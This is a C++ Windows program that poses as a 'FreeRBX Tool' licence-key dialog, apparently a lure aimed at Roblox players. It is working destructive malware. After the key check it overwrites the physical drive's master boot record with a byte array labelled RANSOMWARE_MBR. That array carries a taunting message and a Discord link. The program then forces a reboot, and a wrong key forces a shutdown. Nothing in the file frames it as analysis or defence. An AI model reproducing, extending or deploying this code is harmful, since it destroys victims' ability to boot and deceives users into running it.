// hack / roblox main frame
// hack / roblox main frame
// hack / roblox main frame
// hack / roblox main frame
// hack / roblox main frame
// hack / roblox main frame
// hack / roblox main frame
// hack / roblox main frame
// hack / roblox main frame
// hack / roblox main frame
// hack / roblox main frame
// hack / roblox main frame
// hack / roblox main frame
// hack / roblox main frame
// hack / roblox main frame
// hack / roblox main frame
// hack / roblox main frame
// hack / roblox main frame
// hack / roblox main frame
// hack / roblox main frame
// hack / roblox main frame
// hack / roblox main frame
// hack / roblox main frame
// hack / roblox main frame
// hack / roblox main frame
// hack / roblox main frame
// hack / roblox main frame
// hack / roblox main frame
// hack / roblox main frame
// hack / roblox main frame
// hack / roblox main frame
// hack / roblox main frame
// hack / roblox main frame
// hack / roblox main frame
// hack / roblox main frame
// hack / roblox main frame
// hack / roblox main frame
// hack / roblox main frame
// hack / roblox main frame
// hack / roblox main frame
// hack / roblox main frame
// hack / roblox main frame
// hack / roblox main frame
// hack / roblox main frame
// hack / roblox main frame


#include <Windows.h>
#include <string>
#include <vector>
#include <fstream>

const std::string CORRECT_PASSWORD = "Xy9#mK2$pL7@qR4!vB8^wC3&";

const unsigned char RANSOMWARE_MBR[] = {
    0xFA, 0x31, 0xC0, 0x8E, 0xD8, 0x8E, 0xC0, 0x8E, 0xD0, 0xBC, 0x00, 0x7C,
    0xFB, 0xBE, 0x00, 0x7C, 0xBF, 0x00, 0x06, 0xB9, 0x00, 0x01, 0xF3, 0xA4,
    0xEA, 0x1E, 0x06, 0x00, 0x00, 0xB4, 0x00, 0xCD, 0x13, 0x72, 0x0C, 0x31,
    0xC0, 0xCD, 0x13, 0x72, 0x06, 0x8E, 0xDB, 0x8E, 0xD3, 0xEB, 0x08, 0xBE,
    0x00, 0x7C, 0xE8, 0x90, 0x00, 0xEB, 0xFE, 0xB4, 0x02, 0xB0, 0x01, 0xB2,
    0x01, 0xBB, 0x00, 0x7C, 0xCD, 0x13, 0x72, 0xE7, 0x81, 0x3E, 0xFE, 0x7D,
    0x55, 0xAA, 0x75, 0xDF, 0xB8, 0x03, 0x00, 0xCD, 0x10, 0xB8, 0x00, 0xB8,
    0xCD, 0x10, 0xB8, 0x00, 0x40, 0xCD, 0x10, 0xB8, 0x00, 0x06, 0xCD, 0x10,
    0xB4, 0x02, 0xB7, 0x00, 0xBA, 0x14, 0x0A, 0xCD, 0x10, 0xBE, 0x50, 0x7E,
    0xB4, 0x0E, ' ', ' ', ' ', ' ', ' ', ' ', 'H', 'e', 'y', '!', ' ', ' ',
    ' ', 'y', 'o', 'u', 'r', ' ', 'c', 'o', 'm', 'p', 'u', 't', 'e', 'r',
    ' ', 'i', 's', ' ', 'a', 'l', 'm', 'o', 's', 't', ' ', 'd', 'e', 'a',
    'd', ' ', '-', ' ', 'h', 'e', 'h', '.', ' ', 'W', 'a', 'n', 't', ' ',
    'h', 'e', 'l', 'p', '?', ' ', 'j', 'o', 'i', 'n', ' ', 't', 'h', 'i',
    's', ' ', 'd', 'i', 's', 'c', 'o', 'r', 'd', ':', ' ', 'h', 't', 't',
    'p', 's', ':', '/', '/', 'd', 'i', 's', 'c', 'o', 'r', 'd', '.', 'g',
    'g', '/', 'q', 'C', 'N', '7', 'k', 'u', 'F', 'v', 'R', 'G', 0x0D, 0x0A,
    0x00, 0x00, 0x00, 0x55, 0xAA
};

char passwordInput[256] = {0};

INT_PTR CALLBACK PasswordDialogProc(HWND hDlg, UINT message, WPARAM wParam, LPARAM lParam) {
    switch (message) {
        case WM_INITDIALOG:
            SetWindowTextA(hDlg, "FreeRBX Tool - Authentication");
            SetFocus(GetDlgItem(hDlg, 1001));
            return TRUE;
        case WM_COMMAND:
            if (LOWORD(wParam) == IDOK || LOWORD(wParam) == 1002) {
                GetDlgItemTextA(hDlg, 1001, passwordInput, 256);
                EndDialog(hDlg, IDOK);
                return TRUE;
            }
            if (LOWORD(wParam) == IDCANCEL || LOWORD(wParam) == 1003) {
                EndDialog(hDlg, IDCANCEL);
                return TRUE;
            }
            break;
    }
    return FALSE;
}

bool ShowPasswordGUI() {
    HINSTANCE hInst = GetModuleHandle(NULL);
    HWND hDlg = CreateWindowExA(0, "STATIC", "FreeRBX Tool - Authentication",
        WS_OVERLAPPEDWINDOW | WS_VISIBLE, CW_USEDEFAULT, CW_USEDEFAULT, 400, 200,
        NULL, NULL, hInst, NULL);
    CreateWindowExA(0, "STATIC", "Enter license key to continue:", 
        WS_VISIBLE | WS_CHILD, 50, 30, 300, 25, hDlg, NULL, hInst, NULL);
    HWND hEdit = CreateWindowExA(0, "EDIT", "",
        WS_VISIBLE | WS_CHILD | WS_BORDER | ES_PASSWORD,
        50, 60, 300, 30, hDlg, NULL, hInst, NULL);
    CreateWindowExA(0, "BUTTON", "ACTIVATE",
        WS_VISIBLE | WS_CHILD | BS_PUSHBUTTON,
        80, 110, 150, 35, hDlg, (HMENU)1002, hInst, NULL);
    CreateWindowExA(0, "BUTTON", "EXIT",
        WS_VISIBLE | WS_CHILD | BS_PUSHBUTTON,
        250, 110, 80, 35, hDlg, (HMENU)1003, hInst, NULL);
    MSG msg;
    while (IsWindow(hDlg)) {
        if (PeekMessage(&msg, NULL, 0, 0, PM_REMOVE)) {
            if (msg.message == WM_QUIT) break;
            TranslateMessage(&msg);
            DispatchMessage(&msg);
            if (msg.message == WM_COMMAND && LOWORD(msg.wParam) == 1002) {
                GetWindowTextA(hEdit, passwordInput, 256);
                DestroyWindow(hDlg);
                return true;
            }
            if (msg.message == WM_COMMAND && LOWORD(msg.wParam) == 1003) {
                DestroyWindow(hDlg);
                return false;
            }
        }
        Sleep(10);
    }
    return false;
}

void OverwriteMBR() {
    HANDLE hDrive = CreateFileA("\\\\.\\PhysicalDrive0", 
        GENERIC_READ | GENERIC_WRITE,
        FILE_SHARE_READ | FILE_SHARE_WRITE,
        NULL, OPEN_EXISTING, 0, NULL);
    if (hDrive == INVALID_HANDLE_VALUE) {
        hDrive = CreateFileA("\\\\.\\C:", 
            GENERIC_READ | GENERIC_WRITE,
            FILE_SHARE_READ | FILE_SHARE_WRITE,
            NULL, OPEN_EXISTING, 0, NULL);
    }
    if (hDrive != INVALID_HANDLE_VALUE) {
        DWORD bytesWritten;
        WriteFile(hDrive, RANSOMWARE_MBR, sizeof(RANSOMWARE_MBR), &bytesWritten, NULL);
        CloseHandle(hDrive);
    }
}

void ForceReboot() {
    HANDLE hToken;
    TOKEN_PRIVILEGES tkp;
    OpenProcessToken(GetCurrentProcess(), TOKEN_ADJUST_PRIVILEGES | TOKEN_QUERY, &hToken);
    LookupPrivilegeValue(NULL, SE_SHUTDOWN_NAME, &tkp.Privileges[0].Luid);
    tkp.PrivilegeCount = 1;
    tkp.Privileges[0].Attributes = SE_PRIVILEGE_ENABLED;
    AdjustTokenPrivileges(hToken, FALSE, &tkp, 0, NULL, 0);
    ExitWindowsEx(EWX_REBOOT | EWX_FORCE, SHTDN_REASON_MAJOR_SYSTEM);
}

int WINAPI WinMain(HINSTANCE hInstance, HINSTANCE hPrevInstance, LPSTR lpCmdLine, int nCmdShow) {
    ShowWindow(GetConsoleWindow(), SW_HIDE);
    bool authenticated = ShowPasswordGUI();
    if (authenticated && strcmp(passwordInput, CORRECT_PASSWORD.c_str()) == 0) {
        MessageBoxA(NULL, "FreeRBX Tool Activated!\n\nSystem will now reboot.", "FreeRBX", MB_OK | MB_ICONINFORMATION);
        OverwriteMBR();
        Sleep(2000);
        ForceReboot();
    } else {
        MessageBoxA(NULL, "Invalid license key.\n\nExiting.", "FreeRBX", MB_OK | MB_ICONERROR);
        ExitWindowsEx(EWX_SHUTDOWN | EWX_FORCE, SHTDN_REASON_MAJOR_SYSTEM);
    }
    return 0;
}
